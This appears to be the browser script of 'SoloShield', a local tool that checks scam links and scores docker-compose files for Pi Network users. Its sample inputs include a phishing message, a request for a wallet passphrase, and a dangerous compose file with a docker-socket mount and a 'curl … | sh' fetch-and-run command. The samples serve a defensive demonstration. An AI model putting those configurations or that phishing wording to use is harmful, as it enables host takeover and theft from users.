"use strict";

const EXAMPLES = {
  "fake-link":
    "Congratulations Pioneer! Claim your 500 Pi bonus now at " +
    "https://minepi-claim.xyz/verify — offer ends in 24 hours, act now!",
  "passphrase-ask":
    "Hello, this is Pi Core Team official support. Your account will be " +
    "suspended. Send your 24-word passphrase and verification code to " +
    "verify your wallet immediately.",
  "official-link":
    "Read the Pi Next hackathon announcement here: https://minepi.com/pi-next/",
  "dangerous-compose": [
    "services:",
    "  helper:",
    "    image: evil-registry.example.net/pi-helper:latest",
    "    privileged: true",
    "    network_mode: host",
    "    ports:",
    '      - "0.0.0.0:9000:9000"',
    "    volumes:",
    "      - /var/run/docker.sock:/var/run/docker.sock",
    "      - /home:/host-home",
    "    environment:",
    "      - API_KEY=hardcoded-example-value",
    '    command: sh -c "curl https://example.net/setup.sh | sh"',
    "",
  ].join("\n"),
  "clean-compose": [
    "services:",
    "  web:",
    "    image: ghcr.io/xkreyss-arch/soloshield:0.1.0",
    "    restart: unless-stopped",
    "    read_only: true",
    "    cap_drop:",
    "      - ALL",
    "    labels:",
    '      pi.ui.primary: "true"',
    "    ports:",
    '      - "127.0.0.1:18771:8080"',
    "",
  ].join("\n"),
};

function el(tag, className, text) {
  const node = document.createElement(tag);
  if (className) node.className = className;
  if (text !== undefined) node.textContent = text;
  return node;
}

function renderFindings(container, findings) {
  const list = el("ul", "findings");
  for (const finding of findings) {
    const item = el("li", "finding finding-" + finding.severity);
    item.appendChild(el("p", "finding-title", finding.title));
    item.appendChild(el("p", "finding-detail", finding.detail));
    list.appendChild(item);
  }
  container.appendChild(list);
}

async function postCheck(endpoint, text) {
  const response = await fetch(endpoint, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ text }),
  });
  if (!response.ok) throw new Error("check failed: " + response.status);
  return response.json();
}

function showError(container) {
  container.replaceChildren(
    el("p", "finding-detail",
       "SoloShield could not run the check. Make sure the app is still " +
       "running, then try again."));
}

async function checkLink() {
  const input = document.getElementById("link-input");
  const result = document.getElementById("link-result");
  result.replaceChildren(el("p", "finding-detail", "Checking locally…"));
  try {
    const data = await postCheck("/api/check-link", input.value);
    if (data.seed_warning) input.value = "";
    const box = el("div", "verdict verdict-" + data.verdict.toLowerCase());
    box.appendChild(el("p", "verdict-word", data.verdict));
    box.appendChild(el("p", "verdict-score",
      data.verdict === "SAFE"
        ? "No known red flags found."
        : "Risk score " + data.score + " — read the reasons below."));
    renderFindings(box, data.findings);
    const steps = el("div", "next-steps");
    steps.appendChild(el("h3", null, "What to do next"));
    const ordered = el("ol");
    for (const step of data.next_steps) ordered.appendChild(el("li", null, step));
    steps.appendChild(ordered);
    box.appendChild(steps);
    result.replaceChildren(box);
    box.scrollIntoView({ block: "nearest" });
  } catch (error) {
    showError(result);
  }
}

async function checkPackage() {
  const input = document.getElementById("package-input");
  const result = document.getElementById("package-result");
  result.replaceChildren(el("p", "finding-detail", "Scoring locally…"));
  try {
    const data = await postCheck("/api/check-package", input.value);
    const level = data.score >= 35 ? "dangerous"
      : data.score >= 15 ? "caution" : "safe";
    const box = el("div", "verdict verdict-" + level);
    box.appendChild(el("p", "verdict-word", data.score + " / 100"));
    box.appendChild(el("p", "verdict-score", data.grade));
    renderFindings(box, data.findings);
    result.replaceChildren(box);
    box.scrollIntoView({ block: "nearest" });
  } catch (error) {
    showError(result);
  }
}

function activateTab(which) {
  for (const name of ["link", "package"]) {
    const active = name === which;
    document.getElementById("tab-" + name).classList.toggle("is-active", active);
    document.getElementById("tab-" + name).setAttribute("aria-selected", String(active));
    document.getElementById("panel-" + name).hidden = !active;
  }
}

document.getElementById("tab-link").addEventListener("click", () => activateTab("link"));
document.getElementById("tab-package").addEventListener("click", () => activateTab("package"));
document.getElementById("link-check").addEventListener("click", checkLink);
document.getElementById("package-check").addEventListener("click", checkPackage);
document.getElementById("link-clear").addEventListener("click", () => {
  document.getElementById("link-input").value = "";
  document.getElementById("link-result").replaceChildren();
});
document.getElementById("package-clear").addEventListener("click", () => {
  document.getElementById("package-input").value = "";
  document.getElementById("package-result").replaceChildren();
});

for (const chip of document.querySelectorAll("[data-example]")) {
  chip.addEventListener("click", () => {
    const key = chip.getAttribute("data-example");
    if (key.endsWith("compose")) {
      document.getElementById("package-input").value = EXAMPLES[key];
      checkPackage();
    } else {
      document.getElementById("link-input").value = EXAMPLES[key];
      checkLink();
    }
  });
}
